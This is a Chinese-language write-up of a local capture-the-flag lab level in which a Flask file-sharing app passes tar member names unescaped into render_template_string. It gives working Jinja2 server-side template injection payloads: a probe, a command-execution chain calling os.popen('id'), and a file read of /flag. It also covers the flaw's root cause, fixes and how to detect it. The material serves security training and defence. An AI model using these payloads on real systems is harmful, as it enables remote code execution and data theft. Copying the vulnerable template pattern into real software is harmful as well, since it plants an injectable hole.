# 30 文件列表 WriteUp

## 1. 关卡信息

- 系统：Quire Docs
- 栈：Python 3.12 / Flask 3.0.3（Jinja2 3.1.6）/ tarfile / SQLite
- 容器端口：18330（宿主机）→ 8000（容器）
- 镜像名：30-file-list-web
- flag 环境变量：`PALA_FLAG` / `LAB_FLAG`，入口写入 `/flag`；未注入时拒绝启动

## 2. 环境与启动

```bash
cd upload-labs-next/systems/quire-docs/levels/30-file-list
docker compose -f docker/docker-compose.yaml up -d --build
```
依赖：flask==3.0.3、gunicorn==22.0.0 及传递依赖，src/wheels/ 离线安装。
compose 限制：仅绑定 127.0.0.1:18330，mem_limit 512m，cpus 0.5，无特权。

## 3. 业务链路

文件列表页列出共享 → 「上传分享」上传 .tar → 解包到独立分享目录 → 共享列表页 /view/<token> 展示每个文件名（含分享者、浏览次数）→ /read/<token>/<文件> 下载单个文件 → 首页搜索框按分享者检索。

## 4. 相关源码

关键文件：src/app.py。

- view_share()（约 110–135 行）：遍历分享目录文件名，直接字符串拼接进模板后交给 render_template_string：
```python
for name in files:
    out += '<div class="qd-field"><a href="/read/' + token + "/" + name + '">' + name + "</a></div>"
return render_template_string(out)
```
- api_share()（约 80–108 行）：tarfile extractall 解包，成员名原样落盘（本关考点不是路径穿越，成员名中的 {{ }} 是合法文件名字符）。
- read_file()（约 138–150 行）：拒绝 ".."，按名读文件原文返回，不做模板渲染——是对照端点。
- search()（约 60–68 行）：走模板文件 render_template，自动转义——是 request.args 对照端点。

## 5. 根因

一句话：/view 把解包出来的文件名不经转义拼进模板字符串再渲染，文件名里的模板表达式被 Jinja 求值，攻击者通过 tar 成员名注入任意表达式，在服务端读到 /flag。

## 6. 复现步骤

1. 启动并确认正常业务：
```bash
cd upload-labs-next/systems/quire-docs/levels/30-file-list && docker compose -f docker/docker-compose.yaml up -d --build
python3 - <<'PY'
import tarfile, io
with tarfile.open('normal.tar','w') as t:
    d=b'hello'; i=tarfile.TarInfo('readme.txt'); i.size=len(d); t.addfile(i, io.BytesIO(d))
PY
curl -F 'archive=@normal.tar' http://127.0.0.1:18330/api/share
```
2. 探针：成员名为 {{7*7}} 的 tar，/view 页面出现 49 即确认求值：
```bash
python3 - <<'PY'
import tarfile, io
with tarfile.open('probe.tar','w') as t:
    d=b'x'; i=tarfile.TarInfo('{{7*7}}'); i.size=len(d); t.addfile(i, io.BytesIO(d))
PY
curl -F 'archive=@probe.tar' http://127.0.0.1:18330/api/share
curl http://127.0.0.1:18330/view/<token> | grep 49
```
3. RCE 验证（n00bz 原题解的 request.application 链）：
成员名：`{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}`
/view 页面出现 uid=0(root)。
4. 读 flag。文件名不能含 "/"（会被当成目录），用 chr(47) 拼出斜杠：
成员名：`{{lipsum.__globals__.__builtins__.open(lipsum.__globals__.__builtins__.chr(47)+'flag').read()}}`
/view 页面渲染出 <注入的 flag>。
5. 交叉验证：docker exec quire-30 cat /flag 逐字符一致。

## 7. flag 获取与验证

/view/<token> 渲染后的 HTML 中包含 <注入的 flag>（checks/solve.sh 与容器内 /flag 逐字符比对）。

### 验证与结果

1. 首版读 flag 成员名写作 popen('cat${IFS}/flag')：${IFS} 只能由 shell 展开规避空格，文件名中的 / 字面量仍被 tar 当作路径分隔，成员落盘成目录导致渲染 500；改为 builtins.open(chr(47)+'flag')，无斜杠、无 shell 依赖。
2. grep 断言对含 * 的字面量要用 grep -qF（BRE 下 7* 是量词），否则「搜索框字面回显」误报失败。
3. request.application 链在 Flask 3.0.3 / Werkzeug 3.1.9 实测可用：Jinja 属性访问对 dict 自动回退到下标，__builtins__ 为 dict 时 __import__ 仍可解析。
4. Python 3.12 tarfile 默认 PAX 格式，长成员名（>100 字符）透明处理；extractall 默认 filter=None（完全信任），DeprecationWarning 不影响行为。

## 8. 修复建议

1. view_share() 改用模板文件 render_template，文件名作为变量传入由 Jinja 自动转义；严禁把用户可控字符串拼进模板源码。
2. 解包时对成员名做白名单校验（如仅字母数字、点、短横、下划线），拒绝含控制字符与模板定界符的名字。
3. /read 一类的下载端点保留现有的 ".." 拒绝，并补 realpath 根目录断言。

## 9. 与真实来源的差异声明

来源：n00bzCTF 2024 file-sharing-portal（题解 https://vhxuu.xyz/blog/n00bz24/file-sharing-portal ，含原题源码，本次已取得并核对）与 GHCTF 2025 upload SSTI（https://github.com/daochunhan25/ctf-wps/blob/main/web/GHCTF%202025-upload%20SSTI!.md ，台账记录，未逐行复核）。改编点：
- 业务外壳改为 Quire Docs 文件共享（列表/搜索/浏览次数），原题是最简上传页。
- 原题 flag 文件名随机（需先 ls 再 cat）；本关固定 /flag，用 chr(47) 避开文件名中的斜杠限制，属等价难度。
- 原题带 cron 定时清理 uploads；本关用 compose 数据卷 + down -v 重置代替。
- 规格备注「关键词过滤进阶另计」：本关不加文件名关键词过滤，保持基础形态。
机制核心（tar 解包 + 文件名拼接进 render_template_string）与原题一致。

## 10. 检测与防御视角

- 全局搜 render_template_string，凡拼接用户输入即高危；模板字符串必须静态。
- 文件名是不可信输入，与请求参数同等对待。
